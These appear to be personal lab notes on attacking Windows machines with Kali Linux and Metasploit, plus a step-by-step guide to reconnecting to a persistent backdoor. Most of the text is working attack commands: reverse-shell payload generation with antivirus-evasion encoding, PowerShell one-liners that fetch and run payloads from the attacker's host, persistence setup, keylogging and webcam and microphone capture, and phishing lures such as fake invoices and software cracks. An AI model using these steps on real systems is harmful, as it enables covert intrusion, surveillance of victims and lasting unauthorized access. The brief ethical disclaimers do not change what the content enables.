# Ethical Hacking & Post-Exploitation Lab Notes

## Overview
This document summarizes the key techniques learned for ethical hacking and post-exploitation using Kali Linux and Metasploit against Windows targets. All techniques should only be used on systems you own or have explicit permission to test.

## Table of Contents
1. [Payload Generation](#payload-generation)
2. [Payload Delivery](#payload-delivery)
3. [Establishing Persistence](#establishing-persistence)
4. [Post-Exploitation Techniques](#post-exploitation-techniques)
5. [Troubleshooting Common Issues](#troubleshooting-common-issues)

---

## Payload Generation

### Basic Payload Creation
```bash
# Generate standard meterpreter payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.29.171 LPORT=4444 -f exe -o payload.exe
```

### Advanced Obfuscation Techniques
```bash
# Multi-encoded payload with template (for AV evasion)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.29.171 LPORT=4444 -f exe -e x86/shikata_ga_nai -i 10 -x /usr/share/windows-resources/binaries/plink.exe -k --smallest | msfvenom -a x64 --platform windows -e x64/zutto_dekiru -i 5 -f exe -o LegitimateApp.exe
```

### PowerShell Payload (Fileless Attack)
```bash
# Generate PowerShell payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=192.168.29.171 LPORT=4444 -f psh -o payload.ps1
```

---

## Payload Delivery

### Hosting Payloads
```bash
# Python HTTP server (port 80 requires sudo)
python3 -m http.server 8080

# PHP server alternative
php -S 0.0.0.0:8080
```

### Social Engineering Lures
Effective pretexts for delivery:
- **IT Support**: "Urgent Windows Security Update Required"
- **Finance**: "Overdue Invoice - Password Protected"
- **Software**: "Game Crack/Software Keygen"

### Direct Execution Commands
```powershell
# PowerShell one-liner for download & execution
powershell -Command "Invoke-WebRequest -Uri 'http://192.168.29.171:8080/payload.exe' -OutFile '$env:TEMP\update.exe'; Start-Process '$env:TEMP\update.exe'"

# Alternative method
powershell -ExecutionPolicy Bypass -Command "Invoke-Expression (Invoke-WebRequest -Uri 'http://192.168.29.171:8080/payload.ps1' -UseBasicParsing).Content"
```

---

## Establishing Persistence

### Modern Persistence Method
```bash
# Background current session first (Ctrl+Z)
use exploit/windows/local/persistence
set SESSION 1
set LHOST 192.168.29.171
set LPORT 4444
exploit -j
```

### Listener Setup
```bash
# Standard handler setup
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.29.171
set LPORT 4444
exploit -j
```

---

## Post-Exploitation Techniques

### System Information Gathering
```meterpreter
sysinfo          # System information
getuid           # Current user context
getsystem        # Privilege escalation attempt
```

### Surveillance Commands
```meterpreter
screenshot       # Capture desktop screenshot
webcam_list      # List available webcams
webcam_snap      # Capture webcam image
webcam_stream    # Live webcam feed (close window to stop)
keyscan_start    # Start keylogger
keyscan_dump     # Dump captured keystrokes
keyscan_stop     # Stop keylogger
record_mic       # Record microphone audio
```

### File System Operations
```meterpreter
pwd              # Print working directory
ls               # List files
download <file>  # Download file from target
upload <file>    # Upload file to target
search -f *.txt  # Search for files
```

### System Control
```meterpreter
shell            # Drop to system command prompt
ps               # List running processes
migrate <PID>    # Migrate to another process
reboot           # Reboot target system
```

---

## Troubleshooting Common Issues

### Windows Defender Evasion
1. **Disable Real-time Protection** on target temporarily
2. **Add folder exclusions** for Downloads and Temp directories
3. **Use password-protected ZIP files** to avoid scanning
4. **Rename file extensions** (e.g., .jpg.exe)

### Connection Issues
```bash
# Check firewall settings on Kali
sudo ufw allow 8080
sudo ufw allow 4444

# For VMs: Use Bridged network mode
# Check IP address with: ip a
```

### Handler Not Receiving Connections
1. Verify payload and handler settings match exactly
2. Check for port conflicts
3. Confirm network connectivity between devices
4. Verify firewall isn't blocking connections

### Payload Detection
1. Use Veil-Evasion for better AV bypass: `sudo veil-evasion`
2. Try different encoders and iterations
3. Use custom templates from legitimate software
4. Consider PowerShell-based attacks instead of executables

---

## Important Notes

### Legal and Ethical Considerations
- ✓ Only test on systems you own
- ✓ Get explicit written permission for any testing
- ✓ Understand your local laws regarding security testing
- ✓ Use these skills for defensive security purposes

### Best Practices
1. Always use separate ports for different activities
2. Document your steps for reproducibility
3. Clean up persistence mechanisms after testing
4. Keep your Kali Linux and tools updated
5. Use virtual machines for safe testing environments

### Persistence Cleanup
To remove persistence mechanisms:
1. Check Metasploit logs for created files and registry keys
2. Manually remove payload files from %TEMP% or %APPDATA%
3. Remove registry keys from:
   - `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
   - `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`

---

## Lab Setup Recommendations

### Target Machine Preparation
- Use Windows 10/11 VM for testing
- Disable Windows Defender temporarily for learning
- Create system restore points before testing
- Use snapshots for easy recovery

### Kali Linux Setup
- Use Bridged network mode for VMs
- Maintain updated Metasploit framework: `msfupdate`
- Install additional tools: `sudo apt install veil-evasion windows-binaries`

  # How to Reconnect to a Persistent Backdoor - Step by Step Guide

## Prerequisite: Successful Persistence Installation

Before you can reconnect, you must have successfully installed persistence using the modern method:

```bash
# In Metasploit, after getting initial session:
use exploit/windows/local/persistence
set SESSION 1
set LHOST 192.168.29.171
set LPORT 4444
exploit -j
```

**Output should show:** `[+] Persistent agent installed...` and the location of the payload file.

---

## Reconnection Process After Kali Reboot

### Step 1: Start Your Kali Machine & Open Terminal

Boot up your Kali Linux system and open a new terminal.

### Step 2: Start Metasploit Framework

```bash
msfconsole -q
```
*The `-q` flag starts quietly without the banner.*

### Step 3: Set Up the Exact Same Handler

**This is the most critical step.** The handler must match the persistence configuration exactly.

```bash
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.29.171
set LPORT 4444
exploit -j
```

**Expected output:**
```
[*] Exploit running as background job 0.
[*] Started reverse TCP handler on 192.168.29.171:4444 
```

### Step 4: Trigger the Backdoor Connection

Now you need to wait for one of these events to happen on the target Windows machine:

1.  **The target computer reboots** - The persistence will run at startup.
2.  **The target user logs in** - If you used `-U` option, it runs at user login.
3.  **The scheduled interval elapses** - The backdoor will try to reconnect every few seconds (based on your `-i` interval setting).

**You don't need to do anything on the target machine!** The backdoor works automatically.

### Step 5: Receive the New Session

When the target calls back, you'll see this in your Metasploit console:

```
[*] Sending stage (200774 bytes) to 192.168.29.XXX
[*] Meterpreter session 1 opened (192.168.29.171:4444 -> 192.168.29.XXX:51570)
```

### Step 6: Interact with the New Session

```bash
sessions -l          # List all active sessions
sessions -i 1        # Interact with session number 1
```

**You now have a new Meterpreter session!** 🎉

---

## Visual Workflow

```
Kali Shutdown/Reboot
        ↓
Kali Restarted → Start Handler (Same LHOST:LPORT)
        ↓
Target Activity → Reboot/Login/Scheduled Interval
        ↓
Target Calls Home → Connects to Kali Handler
        ↓
New Meterpreter Session Established
```

---

## Troubleshooting Reconnection Issues

### If No Connection Comes Back:

1.  **Check Handler Configuration:**
    ```bash
    show options
    ```
    *Verify LHOST and LPORT exactly match your persistence settings.*

2.  **Check Firewall:**
    ```bash
    sudo ufw status
    sudo ufw allow 4444
    ```

3.  **Verify Target Activity:**
    - Ensure the target machine is powered on
    - Try rebooting the target manually
    - Have the target user log out and log back in

4.  **Check Persistence Method:**
    - If you used user-level persistence (`-U`), the target user must be logged in
    - If you used system-level persistence, it should work at boot time

### Common Mistakes:

- ❌ **Different PORT** in handler vs persistence
- ❌ **Different IP** address (check with `ip a` after reboot)
- ❌ **Wrong payload type** in handler
- ❌ **Firewall blocking** the connection

### Example Success Scenario:

1.  **Yesterday:** Installed persistence with `LPORT 4444`
2.  **Today:** Kali IP is still `192.168.29.171`
3.  **Setup handler:** `set LPORT 4444`, `set LHOST 192.168.29.171`
4.  **Target reboots** → Connection received!

---

## Pro Tips for Reliable Reconnection

1.  **Use Static IP:** Assign static IP to your Kali machine so it doesn't change after reboot
2.  **Use Common Ports:** Use common ports like 443, 80, or 53 that are less likely to be blocked
3.  **Multiple Persistence:** Install multiple persistence methods as backup
4.  **Document Settings:** Keep notes of your LHOST:LPORT combinations

```bash
# Example for port 80 (HTTP) - less likely to be blocked
set LPORT 80
set LHOST 192.168.29.171
```

## Verification Command

To verify your handler is ready and listening:

```bash
netstat -tulnp | grep 4444
```
*Should show that Metasploit is listening on port 4444*

---

## Remember: Patience is Key!

The persistence mechanism will keep trying to reconnect every few seconds. Even if you don't get immediate connection:

1.  Keep your handler running
2.  Wait for target reboot or user login
3.  The backdoor will eventually call home

**You've now established permanent access** to the target machine! 🔥

*This document is for educational purposes only. Always practice ethical hacking principles.*
